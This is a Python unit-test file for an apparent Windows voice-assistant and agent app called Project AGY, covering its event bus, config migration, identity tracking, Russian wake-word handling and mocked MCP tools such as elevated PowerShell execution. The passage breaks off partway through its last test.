"""Comprehensive unit tests for Project AGY core/* and ProjectAgyApp."""

from __future__ import annotations

import asyncio
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import threading
import time
import unittest

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from core import chimes, config, events, identity, state, tray
from project_agy import ProjectAgyApp


class TestEventBusAndLogging(unittest.TestCase):
    def test_emit_subscribe_wildcard_and_ring_buffer(self) -> None:
        bus = events.EventBus(maxlen=5)
        all_seen: list[str] = []
        dive_seen: list[str] = []

        cb_all = bus.subscribe(lambda t, p: all_seen.append(t))
        bus.subscribe(lambda t, p: dive_seen.append(p["n"]), topic="agydive.*")

        for i in range(8):
            bus.emit("agydive.step" if i % 2 == 0 else "nevada.cmd", {"n": i})

        self.assertEqual(len(all_seen), 8)
        self.assertEqual(dive_seen, [0, 2, 4, 6])
        recent = bus.recent(limit=10)
        self.assertEqual(len(recent), 5)
        self.assertEqual(recent[0]["seq"], 4)
        self.assertEqual(recent[-1]["seq"], 8)
        only_dive = bus.recent(limit=10, topic="agydive.*")
        self.assertTrue(all(e["topic"] == "agydive.step" for e in only_dive))

        removed = bus.unsubscribe(cb_all)
        self.assertEqual(removed, 1)
        bus.emit("nevada.cmd", {"n": 99})
        self.assertEqual(len(all_seen), 8)

    def test_async_subscriber(self) -> None:
        bus = events.EventBus()
        got: list[dict] = []

        async def _run() -> None:
            loop = asyncio.get_running_loop()
            bus.attach_loop(loop)

            async def _sub(topic: str, payload: dict) -> None:
                got.append({"topic": topic, **payload})

            bus.subscribe(_sub, topic="identity.changed")
            bus.emit("identity.changed", {"actor": "agydive"})
            await asyncio.sleep(0.05)

        asyncio.run(_run())
        self.assertEqual(got, [{"topic": "identity.changed", "actor": "agydive"}])

    def test_rotating_utf8_logger(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            logger = events.setup_logging(tmp, filename="test_utf8.log", console=False)
            logger.info("Привет Project AGY — проверка UTF-8")
            for h in logger.handlers:
                h.flush()
            text = (Path(tmp) / "test_utf8.log").read_text(encoding="utf-8")
            self.assertIn("Привет Project AGY", text)
            # Clean up temporary handler so tempdir removes cleanly on Windows
            for h in list(logger.handlers):
                if getattr(h, "baseFilename", "").endswith("test_utf8.log"):
                    h.close()
                    logger.removeHandler(h)


class TestIdentityTracker(unittest.TestCase):
    def test_chain_labels_and_scope_restore(self) -> None:
        bus = events.EventBus()
        seen: list[dict] = []
        bus.subscribe(lambda t, p: seen.append(p), topic="identity.changed")

        tracker = identity.IdentityTracker(event_bus=bus, initial_actor="nevada", silent=False)
        snap0 = tracker.snapshot()
        self.assertEqual(snap0["actor"], "nevada")
        self.assertEqual(snap0["color"], "#00C2A8")
        self.assertEqual(snap0["chain_label"], "NEVADA")

        with tracker.scope(
            "agydive", parent="nevada", silent=True, source="phone", task="click ok", step=2, total_steps=6
        ) as active:
            self.assertEqual(active["chain_label"], "PHONE → AGYQUICKTASK → AGYDIVE")
            self.assertEqual(active["color"], "#64748B")
            self.assertEqual(active["step"], 2)
            self.assertEqual(active["total_steps"], 6)

        restored = tracker.snapshot()
        self.assertEqual(restored["actor"], "nevada")
        self.assertFalse(restored["silent"])
        self.assertEqual(restored["chain_label"], "NEVADA")
        self.assertEqual(len(seen), 2)

    def test_actor_colors_and_silent_tint(self) -> None:
        self.assertEqual(identity.get_actor_meta("antigravity")["active_color"], "#7C5CFC")
        self.assertEqual(identity.get_actor_meta("nevada")["active_color"], "#00C2A8")
        self.assertEqual(identity.get_actor_meta("agydive")["active_color"], "#FF8A00")
        self.assertEqual(identity.get_actor_meta("nevada", silent=True)["active_color"], "#64748B")
        self.assertEqual(
            identity.format_chain_label("agydive", parent="nevada", silent=True),
            "AGYQUICKTASK → AGYDIVE",
        )

    def test_update_parent_unset_vs_explicit_none(self) -> None:
        bus = events.EventBus()
        tracker = identity.IdentityTracker(event_bus=bus, initial_actor="agydive", silent=False)
        tracker.set("agydive", parent="nevada", silent=True, state="working")
        self.assertEqual(tracker.snapshot()["parent"], "nevada")
        # Omitting parent preserves it
        tracker.update(state="thinking")
        self.assertEqual(tracker.snapshot()["parent"], "nevada")
        # Passing parent=None explicitly clears it
        tracker.update(actor="nevada", parent=None, state="idle")
        self.assertIsNone(tracker.snapshot()["parent"])
        self.assertEqual(tracker.snapshot()["chain_label"], "AGYQUICKTASK")


class TestConfig(unittest.TestCase):
    def test_defaults_migration_and_env_override(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            legacy = tmp_path / "legacy.json"
            legacy.write_text(
                json.dumps(
                    {
                        "pairingToken": "test-migrated-tok-123",
                        "activeConversationId": "conv-abc",
                        "publicUrl": "https://example.ts.net",
                        "allowPcCommands": False,
                        "voiceModel": "old-slow-model",  # must NOT overwrite new fast default
                    }
                ),
                encoding="utf-8",
            )
            cfg_path = tmp_path / "config.json"
            old_env = os.environ.get("PROJECT_AGY_PORT")
            os.environ["PROJECT_AGY_PORT"] = "19876"
            try:
                cfg = config.ProjectAgyConfig.load(
                    config_path=cfg_path,
                    legacy_config_path=legacy,
                    create_if_missing=True,
                )
            finally:
                if old_env is None:
                    os.environ.pop("PROJECT_AGY_PORT", None)
                else:
                    os.environ["PROJECT_AGY_PORT"] = old_env

            self.assertEqual(cfg.pairing_token, "test-migrated-tok-123")
            self.assertEqual(cfg.active_conversation_id, "conv-abc")
            self.assertEqual(cfg.public_url, "https://example.ts.net")
            self.assertFalse(cfg.allow_pc_commands)
            self.assertEqual(cfg.voice_model, "gemini-helium-low")
            self.assertEqual(cfg.fallback_model, "gemini-helium-xhigh")
            self.assertEqual(cfg.chat_model, "gemini-helium-low")
            self.assertEqual(cfg.stt_engine, "tinyasr")
            self.assertEqual(cfg.tts_provider, "silero")
            self.assertEqual(cfg.voice_name, "baya")
            self.assertEqual(cfg.voice_rate, "+0%")
            self.assertEqual(cfg.assistant_name, "Nevada")
            self.assertEqual(cfg.port, 19876)
            self.assertTrue(cfg_path.exists())

            # Redacted dict hides secret
            redacted = cfg.to_dict(include_secrets=False)
            self.assertEqual(redacted["pairingToken"], "<redacted>")

    def test_random_token_without_legacy(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = config.ProjectAgyConfig.load(
                config_path=Path(tmp) / "cfg.json",
                legacy_config_path=Path(tmp) / "missing.json",
                create_if_missing=True,
            )
            self.assertGreaterEqual(len(cfg.pairing_token), 16)
            self.assertNotEqual(cfg.pairing_token, "XdazEfn8I7xPmXNjlx2pig")

    def test_writable_snake_aliases_and_paths_property(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = config.ProjectAgyConfig.load(
                config_path=Path(tmp) / "cfg.json",
                legacy_config_path=Path(tmp) / "missing.json",
                create_if_missing=True,
            )
            self.assertEqual(cfg.paths, config.paths)
            cfg.nevada_silent = True
            cfg.voice_rate = "+10%"
            cfg.agydive_mode = "guide"
            cfg.gaming_mode = True
            cfg.wake_enabled = False
            cfg.stt_engine = "gigaam"
            cfg.tts_provider = "local_piper"
            cfg.voice_name = "ru_RU-irina-medium"
            cfg.active_actor = "agydive"
            cfg.overlay_enabled = False
            cfg.models_dir = tmp
            self.assertTrue(cfg.nevadaSilent)
            self.assertEqual(cfg.voiceRate, "+10%")
            self.assertEqual(cfg.agydiveMode, "guide")
            self.assertTrue(cfg.gamingMode)
            self.assertFalse(cfg.wakeEnabled)
            self.assertEqual(cfg.sttEngine, "gigaam")
            self.assertEqual(cfg.ttsProvider, "local_piper")
            self.assertEqual(cfg.voiceName, "ru_RU-irina-medium")
            self.assertEqual(cfg.activeActor, "agydive")
            self.assertFalse(cfg.overlayEnabled)
            self.assertEqual(cfg.models_dir, Path(tmp))


class TestStateAndMutex(unittest.TestCase):
    def test_mutex_uniqueness(self) -> None:
        name = f"Local\\ProjectAGY_Test_{os.getpid()}_{time.time_ns()}"
        m1 = state.SingleInstanceMutex(name)
        m2 = state.SingleInstanceMutex(name)
        self.assertTrue(m1.acquire())
        try:
            self.assertFalse(m2.acquire())
            self.assertTrue(m2.already_running)
        finally:
            m1.release()
        self.assertTrue(m2.acquire())
        m2.release()

    def test_runtime_roundtrip_and_pid_shutdown(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            rt = Path(tmp) / "runtime.json"
            state.write_runtime(rt, port=18765, version="2.0.0", health={"ok": True})
            info = state.read_runtime(rt)
            assert info is not None
            self.assertEqual(info["port"], 18765)
            self.assertEqual(info["pid"], os.getpid())
            self.assertTrue(state.is_pid_running(os.getpid()))
            self.assertFalse(state.clear_runtime(rt, only_if_pid=999999))
            self.assertTrue(state.clear_runtime(rt, only_if_pid=os.getpid()))

            # Spawn harmless sleeping python child and verify targeted PID shutdown
            proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
            try:
                self.assertTrue(state.is_pid_running(proc.pid))
                state.write_runtime(rt, port=18765, pid=proc.pid)
                # Empty cmdline must fail closed when verify_substring is set
                orig_get = state._get_process_cmdline_win32
                state._get_process_cmdline_win32 = lambda _pid: ""
                try:
                    self.assertFalse(
                        state.stop_pid_cleanly(proc.pid, timeout=1.0, verify_substring="time.sleep")
                    )
                    self.assertTrue(state.is_pid_running(proc.pid))
                finally:
                    state._get_process_cmdline_win32 = orig_get
                res = state.stop_running_instance(rt, timeout=3.0, verify_substring="time.sleep")
                self.assertTrue(res["ok"])
                self.assertTrue(res["stopped"])
                proc.wait(timeout=3.0)
                self.assertFalse(state.is_pid_running(proc.pid))
            finally:
                if proc.poll() is None:
                    proc.kill()


class TestChimesAndTrayIcon(unittest.TestCase):
    def test_all_chimes_duration_and_silent_gate(self) -> None:
        for cue in chimes.CUE_SPECS:
            dur = chimes.cue_duration_ms(cue)
            if cue == "restart":
                self.assertGreaterEqual(dur, 450.0)
                self.assertLessEqual(dur, 12000.0)
            elif cue in ("wake", "done", "antigravity", "nevada", "agydive", "call_connect"):
                self.assertGreaterEqual(dur, 450.0)
                self.assertLessEqual(dur, 580.0)
                self.assertEqual(len(chimes.CUE_SPECS[cue]), 3)
            else:
                self.assertGreaterEqual(dur, 55.0)
                self.assertLessEqual(dur, 185.0)
            pcm = chimes.synthesize_cue_pcm16(cue)
            self.assertGreater(len(pcm), 1000)
        # Verify "done" is the exact pitch reverse of "wake"
        wake_freqs = [s[2] for s in chimes.CUE_SPECS["wake"]]
        done_freqs = [s[3] for s in chimes.CUE_SPECS["done"]]
        self.assertEqual(wake_freqs, list(reversed(done_freqs)))

        played: list[str] = []
        done_ev = threading.Event()

        def fake_play(pcm: bytes, sr: int) -> None:
            played.append(f"{sr}:{len(pcm)}")
            done_ev.set()

        player = chimes.ChimePlayer(enabled=True, silent=True, play_fn=fake_play)
        self.assertFalse(player.play("wake"))
        self.assertTrue(player.play("silent_tick", force=True))
        self.assertTrue(done_ev.wait(timeout=1.0))
        self.assertEqual(len(played), 1)
        # Synchronous play_sync completes before returning
        self.assertTrue(player.play_sync("restart", force=True))
        self.assertEqual(len(played), 2)

    def test_tray_icon_ico_rendering(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            for color, silent, gaming, busy in [
                ("#7C5CFC", False, False, False),
                ("#00C2A8", False, True, False),
                ("#64748B", True, False, False),
                ("#FF8A00", False, False, True),
            ]:
                out = tray.render_actor_icon_ico(
                    Path(tmp) / f"{color.strip('#')}_{int(silent)}.ico",
                    color=color,
                    silent=silent,
                    gaming=gaming,
                    busy=busy,
                )
                self.assertTrue(out.exists())
                self.assertGreater(out.stat().st_size, 500)


class _MockSubsystem:
    def __init__(self) -> None:
        self.started = False
        self.stopped = False
        self.silent = False
        self.gaming = False
        self.commands: list[tuple[str, str]] = []
        self.cancelled = False

    def start(self) -> None:
        self.started = True

    def stop(self) -> None:
        self.stopped = True

    def set_silent(self, val: bool) -> None:
        self.silent = val

    def set_gaming_mode(self, val: bool) -> None:
        self.gaming = val

    def handle_command(self, text: str, source: str = "voice", force_target: str | None = None) -> dict:
        self.commands.append((source, text))
        return {"ok": True, "reply": "ok"}

    def cancel(self, reason: str = "user") -> None:
        self.cancelled = True

    def update_identity(self, snap: dict) -> None:
        pass

    def set_hud_callbacks(self, **kwargs) -> None:
        pass

    def health(self) -> dict:
        return {"ok": True}

    def status(self) -> dict:
        return {"ok": True}


class TestProjectAgyApp(unittest.TestCase):
    def test_app_lifecycle_and_mode_switches(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            cfg = config.ProjectAgyConfig.load(
                config_path=tmp_path / "config.json",
                legacy_config_path=tmp_path / "none.json",
                create_if_missing=True,
            )
            v, d, n, b = _MockSubsystem(), _MockSubsystem(), _MockSubsystem(), _MockSubsystem()
            app = ProjectAgyApp(
                cfg=cfg,
                port=18999,
                no_tray=True,
                no_overlay=True,
                voice=v,
                agydive=d,
                nevada=n,
                bridge=b,
                runtime_path=tmp_path / "runtime.json",
                console_log=False,
            )
            app.start()
            try:
                self.assertTrue(v.started and d.started and n.started and b.started)
                self.assertTrue((tmp_path / "runtime.json").exists())
                app.set_silent(True)
                self.assertTrue(v.silent and n.silent and d.silent)
                app.set_gaming_mode(True)
                self.assertTrue(v.gaming and n.gaming)
                app.switch_mode("agydive_guide")
                self.assertEqual(app.identity.snapshot()["actor"], "agydive")
                app.panic_stop("unit_test")
                self.assertTrue(d.cancelled)
                # Ensure voice on_interrupt(abort_ms) stops TTS without killing active AgyDive on a 60ms noise burst
                d.cancelled = False
                captured_cb = {}
                class _CapVoice(_MockSubsystem):
                    def __init__(self):
                        super().__init__()
                        self.stopped_tts = False
                    def on_interrupt(self, cb):
                        captured_cb["interrupt"] = cb
                    def stop_speaking(self):
                        self.stopped_tts = True
                cv = _CapVoice()
                app.voice = cv
                try:
                    app._wire_callbacks()
                    captured_cb["interrupt"](12.5)
                    self.assertTrue(cv.stopped_tts)
                    self.assertFalse(d.cancelled)
                finally:
                    app.voice = v
                h = app.health()
                import core as _core
                self.assertEqual(h["version"], _core.__version__)
                # Config validation: invalid port ignored, wakeWords deduped, agydiveMode normalized
                changed = cfg.apply_dict({"port": 99999, "agydiveMode": "AUTO", "wakeWords": ["Невада", "невада", "AgyDive"]})
                self.assertEqual(cfg.port, 18999)
                self.assertEqual(cfg.agydiveMode, "auto")
                self.assertEqual(len(cfg.wakeWords), 2)
                self.assertIn("agydiveMode", changed)

                # Voice-emitted nevada.silent syncs config, chimes, and agydive
                app.bus.emit("nevada.silent", {"silent": False})
                self.assertFalse(cfg.nevadaSilent)
                self.assertFalse(app.chimes.silent)
                self.assertFalse(d.silent)

                # Verify voice wake/partial/final do NOT leak raw recognized speech onto PC identity or EventBus
                seen_voice_events: list[tuple[str, dict]] = []
                app.bus.subscribe(lambda t, p: seen_voice_events.append((t, p)), topic="voice.*")
                cap_voice: dict = {}

                class _VoiceLeakCheck(_MockSubsystem):
                    def on_wake(self, cb):
                        cap_voice["wake"] = cb
                    def on_partial(self, cb):
                        cap_voice["partial"] = cb
                    def on_final(self, cb):
                        cap_voice["final"] = cb

                app.voice = _VoiceLeakCheck()
                try:
                    app._wire_callbacks()
                    class _FakeWake:
                        actor = "nevada"
                        command = "Секретная кривая фраза с опечаткой"
                    cap_voice["wake"](_FakeWake())
                    self.assertNotIn("Секретная", app.identity.snapshot()["task"])
                    self.assertNotIn("опечаткой", app.identity.snapshot()["task"])
                    cap_voice["partial"]("Частичная опечатка")
                    cap_voice["final"]("Финальная опечатка")
                    time.sleep(0.05)  # allow daemon voice-turn thread to finish before swapping app.agydive
                    joined = json.dumps(seen_voice_events, ensure_ascii=False)
                    self.assertNotIn("Секретная", joined)
                    self.assertNotIn("Частичная", joined)
                    self.assertNotIn("Финальная", joined)
                finally:
                    app.voice = v

                # _on_speech_start must NOT cancel queued OR audibly playing TTS (raw 60 ms energy onset
                # self-aborts laptop speakers with no AEC). Verified wake/PTT/interrupt cancel TTS instead!
                class _PendingTtsVoice(_MockSubsystem):
                    def __init__(self) -> None:
                        super().__init__()
                        self.stopped_calls = 0
                        self.is_speaking = False
                    def on_speech_start(self, cb):
                        cap_voice["speech_start"] = cb
                    def on_wake(self, cb):
                        cap_voice["wake"] = cb
                    def stop_speaking(self):
                        self.stopped_calls += 1

                pv = _PendingTtsVoice()
                app.voice = pv
                try:
                    app._wire_callbacks()
                    cap_voice["speech_start"]()
                    self.assertEqual(pv.stopped_calls, 0)
                    pv.is_speaking = True
                    cap_voice["speech_start"]()
                    self.assertEqual(pv.stopped_calls, 0)
                    from voice.wake import WakeResult as _WR
                    cap_voice["wake"](_WR(matched=True, actor="nevada", wake_word="невада", command=""))
                    self.assertEqual(pv.stopped_calls, 1)
                finally:
                    app.voice = v

                # Instant "Невада" exits AgyDive (+ exact 4.0s follow-up window), "Невада, <cmd>" runs in Nevada!
                class _SessionDive(_MockSubsystem):
                    def __init__(self) -> None:
                        super().__init__()
                        self.active = True
                        self.watching = False
                        self.finals: list[str] = []
                        self.exited: list[str] = []
                        self.cancelled_reasons: list[str] = []
                    def is_session_active(self) -> bool:
                        return self.active
                    def is_watching(self) -> bool:
                        return self.watching
                    def on_voice_final(self, text: str) -> None:
                        self.finals.append(text)
                    def exit_session(self, reason: str = "") -> None:
                        self.exited.append(reason)
                        self.active = False
                    def cancel(self, reason: str = "user") -> None:
                        self.cancelled_reasons.append(reason)
                        self.watching = False

                class _WindowVoice(_MockSubsystem):
                    def __init__(self) -> None:
                        super().__init__()
                        self.windows: list[float] = []
                    def open_active_window(self, seconds: float = 4.0) -> None:
                        self.windows.append(seconds)

                class _ForceCapNevada(_MockSubsystem):
                    def __init__(self) -> None:
                        super().__init__()
                        self.calls: list[tuple[str, str, str | None]] = []
                    def handle_command(self, text: str, source: str = "voice", force_target: str | None = None) -> dict:
                        self.calls.append((source, text, force_target))
                        return {"ok": True, "reply": "ok"}

                sdive = _SessionDive()
                wvoice = _WindowVoice()
                fnev = _ForceCapNevada()
                app.agydive = sdive
                app.voice = wvoice
                app.nevada = fnev
                try:
                    # Bare "Невада!" immediately exits AgyDive and opens 4.0s listen window
                    app._handle_voice_text("Невада!")
                    self.assertEqual(sdive.finals, [])
                    self.assertEqual(sdive.exited, ["voice_nevada_interrupt"])
                    self.assertEqual(wvoice.windows, [4.0])
                    self.assertEqual(app.identity.snapshot()["actor"], "nevada")
                    self.assertEqual(app.identity.snapshot()["state"], "listening")

                    # "Невада, поставь таймер на 5 минут" exits watching AgyDive and runs on Nevada
                    sdive.active = False
                    sdive.watching = True
                    app._handle_voice_text("Невада, поставь таймер на 5 минут")
                    self.assertIn("voice_nevada_interrupt", sdive.cancelled_reasons)
                    self.assertEqual(fnev.calls[-1], ("voice", "поставь таймер на 5 минут", "nevada"))

                    # "Невада, заканчивай." still exits full session
                    sdive.active = True
                    app._handle_voice_text("Невада, заканчивай.")
                    self.assertTrue(len(sdive.exited) >= 2)
                finally:
                    app.agydive = d
                    app.voice = v
                    app.nevada = n

                # Commentator preserved on voice_interrupt, stopped on hud_stop!
                class _CommNevada(_MockSubsystem):
                    def __init__(self) -> None:
                        super().__init__()
                        self.comm_enabled = True
                        self.calls: list[tuple[str, str, str | None]] = []
                    def set_commentator(self, enabled: bool, interval_s: float = 15.0) -> dict:
                        self.comm_enabled = bool(enabled)
                        return {"enabled": self.comm_enabled, "interval_s": interval_s}
                    def handle_command(self, text: str, source: str = "voice", force_target: str | None = None) -> dict:
                        self.calls.append((source, text, force_target))
                        return {"ok": True, "reply": "ok"}

                cnev = _CommNevada()
                app.nevada = cnev
                try:
                    app.panic_stop("voice_interrupt")
                    self.assertTrue(cnev.comm_enabled)
                    app.panic_stop("hud_stop")
                    self.assertFalse(cnev.comm_enabled)
                finally:
                    app.nevada = n

                # Single bare "Невада" outside AgyDive extends 4.0s window without calling slow LLM!
                restarts: list[str] = []
                wvoice2 = _WindowVoice()
                cnev2 = _CommNevada()
                app.voice = wvoice2
                app.nevada = cnev2
                app._restart_launcher = lambda: restarts.append("restarted")
                app.chimes._play_fn = lambda _pcm, _sr: None
                app.set_silent(False)
                try:
                    app._handle_voice_text("Невада")
                    self.assertEqual(cnev2.calls, [])
                    self.assertEqual(wvoice2.windows, [4.0])
                    # Real command resets counter
                    app._handle_voice_text("Невада")
                    app._handle_voice_text("какая погода")
                    self.assertEqual(len(restarts), 0)
                    # 3 separate bare hits within 15s trigger restart ONCE (cooldown blocks 4th)
                    app._handle_voice_text("Невада")
                    app._handle_voice_text("Невада")
                    self.assertEqual(len(restarts), 0)
                    app._handle_voice_text("Невада")
                    self.assertEqual(len(restarts), 1)
                    self.assertTrue(app._stop_event.is_set())
                    self.assertFalse(app._restart_requested)
                    app._handle_voice_text("Невада, Невада, Невада!")
                    self.assertEqual(len(restarts), 1)

                    # Single-phrase triple "Невада, Невада, Невада!" on fresh state triggers restart once
                    app._restart_triggered = False
                    app._restart_cooldown_until = 0.0
                    app._stop_event.clear()
                    app._handle_voice_text("Невада, Невада, Невада!")
                    self.assertEqual(len(restarts), 2)
                    self.assertTrue(app._stop_event.is_set())

                    # Regression: wake.py strips the 1st "Невада" into result.word, so
                    # "Невада, Невада, Невада" arrives in _on_wake as command="Невада, Невада"!
                    wake_cb = {}
                    class _WakeCapVoice(_WindowVoice):
                        def on_wake(self, cb):
                            wake_cb["wake"] = cb
                    app.voice = _WakeCapVoice()
                    app._wire_callbacks()
                    app._restart_triggered = False
                    app._restart_cooldown_until = 0.0
                    app._stop_event.clear()
                    app._reset_bare_nevada_hits()

                    class _FakeWakeRes:
                        def __init__(self, actor: str, command: str) -> None:
                            self.actor = actor
                            self.command = command

                    # 2-word phrase ("Невада, Невада" -> wake_cmd="Невада") + its dup on_final must NOT restart!
                    wake_cb["wake"](_FakeWakeRes("nevada", "Невада"))
                    app._handle_voice_text("Невада")
                    self.assertEqual(len(restarts), 2)
                    # A genuine 3rd bare "Невада" triggers restart!
                    app._handle_voice_text("Невада")
                    self.assertEqual(len(restarts), 3)

                    # 3-word phrase ("Невада, Невада, Невада" -> wake_cmd="Невада, Невада") restarts IMMEDIATELY!
                    app._restart_triggered = False
                    app._restart_cooldown_until = 0.0
                    app._stop_event.clear()
                    app._reset_bare_nevada_hits()
                    wake_cb["wake"](_FakeWakeRes("nevada", "Невада, Невада"))
                    self.assertEqual(len(restarts), 4)
                    # Trailing on_final after restart started is ignored
                    app._handle_voice_text("Невада, Невада")
                    self.assertEqual(len(restarts), 4)

                    # Bare wake (command="") followed immediately by 2 bare "Невада" calls restarts on 3rd!
                    app._restart_triggered = False
                    app._restart_cooldown_until = 0.0
                    app._stop_event.clear()
                    app._reset_bare_nevada_hits()
                    wake_cb["wake"](_FakeWakeRes("nevada", ""))
                    app._handle_voice_text("Невада")
                    self.assertEqual(len(restarts), 4)
                    app._handle_voice_text("Невада")
                    self.assertEqual(len(restarts), 5)
                finally:
                    app.voice = v
                    app.nevada = n
                    app._stop_event.clear()
                    app._restart_triggered = False
                    app._restart_cooldown_until = 0.0

                # _wait_for_pid_exit returns immediately on exited/zero PID
                from project_agy import _wait_for_pid_exit
                self.assertTrue(_wait_for_pid_exit(0, timeout_s=0.5))
                self.assertTrue(_wait_for_pid_exit(99999999, timeout_s=1.0))
            finally:
                app.stop()
            self.assertTrue(v.stopped and d.stopped and n.stopped and b.stopped)
            self.assertFalse((tmp_path / "runtime.json").exists())


class TestMcpSchemaAndFallback(unittest.TestCase):
    def test_mcp_has_24_tools_and_no_fallback_on_http_error(self) -> None:
        import importlib.util
        from unittest.mock import patch

        mcp_path = PROJECT_ROOT / "mcp" / "project_agy_mcp.py"
        spec = importlib.util.spec_from_file_location("project_agy_mcp_test", str(mcp_path))
        assert spec is not None and spec.loader is not None
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)

        tools = asyncio.run(mod.mcp.list_tools())
        names = {t.name for t in tools}
        self.assertEqual(len(names), 52, f"Expected 52 MCP tools, got {len(names)}: {sorted(names)}")
        self.assertIn("pc_mouse", names)
        self.assertIn("pc_run_admin", names)
        self.assertIn("nevada_command", names)
        self.assertIn("agydive_task", names)
        self.assertIn("tester", names)
        self.assertIn("check-limit", names)
        self.assertIn("phone_call", names)
        for nt in (
            "ui_tree", "ui_action", "screen_wait_change", "pc_ocr", "service_ctl",
            "system_diag", "active_context", "pc_toast", "voice_speak", "shared_memory", "pc_checkpoint",
            "push_notify", "check-processes", "win_events", "net_diag", "log_watch",
            "clipboard_history", "power_ctl", "audio_device_ctl", "startup_audit",
            "winget_check", "gpu_sensors", "window_snap", "archive_helper",
            "qr_tool", "diff_preview", "usb_devices", "adb_quick",
        ):
            self.assertIn(nt, names)
        self.assertIn("tester", mod.SERVER_INSTRUCTIONS)
        self.assertIn("check-limit", mod.SERVER_INSTRUCTIONS)
        self.assertIn("pc_run_admin", mod.SERVER_INSTRUCTIONS)

        # Mock pc_run_admin without triggering any real UAC popup: script wrapping, UAC cancel, and cleanup
        class _FakeProc:
            def __init__(self, rc: int) -> None:
                self.returncode = rc
                self.stdout = ""
                self.stderr = ""

        seen_ps_files: list[Path] = []

        def _fake_cancel(cmd, **kwargs):
            launcher = Path(cmd[-1])
            seen_ps_files.append(launcher)
            text = launcher.read_text(encoding="utf-8-sig")
            self.assertIn("-Verb RunAs", text)
            self.assertIn("1223", text)
            return _FakeProc(1223)

        with patch.object(mod.subprocess, "run", side_effect=_fake_cancel):
            cancel_res = json.loads(mod.pc_run_admin("Write-Output 'hi'", reason="test cancel", timeout_seconds=30))
        self.assertFalse(cancel_res["ok"])
        self.assertTrue(cancel_res["cancelled"])
        self.assertTrue(all(not p.exists() for p in seen_ps_files))

        def _fake_ok(cmd, **kwargs):
            launcher = Path(cmd[-1])
            prefix = launcher.name[: -len("launcher.ps1")]
            tmp = launcher.parent
            inner_txt = (tmp / f"{prefix}inner.ps1").read_text(encoding="utf-8-sig")
            self.assertIn("Write-Output 'Привет'", inner_txt)
            (tmp / f"{prefix}out.txt").write_text("Привет из админа\n", encoding="utf-8")
            (tmp / f"{prefix}err.txt").write_text("", encoding="utf-8")
            (tmp / f"{prefix}code.txt").write_text("0", encoding="utf-8")
            return _FakeProc(0)

        with patch.object(mod.subprocess, "run", side_effect=_fake_ok):
            ok_res = json.loads(mod.pc_run_admin("Write-Output 'Привет'", reason="test ok", timeout_seconds=30))
        self.assertTrue(ok_res["ok"])
        self.assertEqual(ok_res["exitCode"], 0)
        self.assertEqual(ok_res["stdout"], "Привет из админа")

        # Verify 5h-only strategy thresholds AND check-every-action policy (low weekly must NOT override 5h!)
        for frac_5h, expected_strat, expected_every, expected_freq in (
            (0.85, "quality", False, "normal"),
            (0.151, "quality", False, "normal"),
            (0.15, "quality", True, "after_every_action"),
            (0.10, "quality", True, "after_every_action"),
            (0.099, "economy", True, "after_every_action"),
            (0.05, "economy", True, "after_every_action"),
            (0.049, "minimal", False, "stop"),
            (0.01, "minimal", False, "stop"),
        ):
            sample = {
                "command": {
                    "data": {
                        "groups": [
                            {
                                "name": "Gemini Models",
                                "buckets": [
                                    {"id": "gemini-weekly", "window": "weekly", "remaining_fraction": 0.02, "reset_time": "2026-12-27T15:08:50Z"},
                                    {"id": "gemini-5h", "window": "5h", "remaining_fraction": frac_5h, "reset_time": "2026-12-25T21:59:38Z"},
                                ],
                            }
                        ]
                    }
                }
            }
            parsed = mod._parse_usage_payload(sample)
            self.assertTrue(parsed["ok"])
            self.assertEqual(parsed["window"], "5h")
            self.assertEqual(parsed["strategy"], expected_strat)
            self.assertEqual(parsed["checkEveryAction"], expected_every)
            self.assertEqual(parsed["checkFrequency"], expected_freq)
            self.assertEqual(parsed["groups"]["gemini"]["checkEveryAction"], expected_every)
            self.assertEqual(parsed["groups"]["gemini"]["checkFrequency"], expected_freq)
            self.assertEqual(parsed["remainingPercent"], round(frac_5h * 100.0, 1))
            if expected_freq == "stop":
                self.assertIn("НЕ вызывай", parsed["advice"])
            elif expected_every:
                self.assertIn("ПОСЛЕ КАЖДОГО", parsed["advice"])

        # Verify adaptive cache TTL: 2s when 5-15% (after_every_action), 15s otherwise
        class _UsageProc:
            def __init__(self, payload: dict) -> None:
                self.returncode = 0
                self.stdout = json.dumps(payload)
                self.stderr = ""

        def _make_usage(frac_5h: float) -> dict:
            return {
                "command": {
                    "data": {
                        "groups": [
                            {
                                "name": "Gemini Models",
                                "buckets": [
                                    {"id": "gemini-5h", "window": "5h", "remaining_fraction": frac_5h, "reset_time": "2026-12-25T21:59:38Z"},
                                ],
                            }
                        ]
                    }
                }
            }

        orig_cache = dict(mod._LIMIT_CACHE)
        try:
            mod._LIMIT_CACHE["ts"] = 0.0
            mod._LIMIT_CACHE["raw"] = None
            with patch.object(mod.subprocess, "run", return_value=_UsageProc(_make_usage(0.14))) as run_mock:
                with patch.object(mod.time, "monotonic", side_effect=[100.0, 101.0, 102.5]):
                    _, c1 = mod._fetch_usage_json()
                    _, c2 = mod._fetch_usage_json()
                    _, c3 = mod._fetch_usage_json()
                self.assertEqual((c1, c2, c3), (False, True, False))
                self.assertEqual(run_mock.call_count, 2)

            mod._LIMIT_CACHE["ts"] = 0.0
            mod._LIMIT_CACHE["raw"] = None
            with patch.object(mod.subprocess, "run", return_value=_UsageProc(_make_usage(0.25))) as run_mock:
                with patch.object(mod.time, "monotonic", side_effect=[200.0, 205.0]):
                    _, c1 = mod._fetch_usage_json()
                    _, c2 = mod._fetch_usage_json()
                self.assertEqual((c1, c2), (False, True))
                self.assertEqual(run_mock.call_count, 1)
        finally:
            mod._LIMIT_CACHE.clear()
            mod._LIMIT_CACHE.update(orig_cache)

        # Verify error fallback does not trigger per-action retry spam
        with patch.object(mod, "_fetch_usage_json", side_effect=RuntimeError("cli boom")):
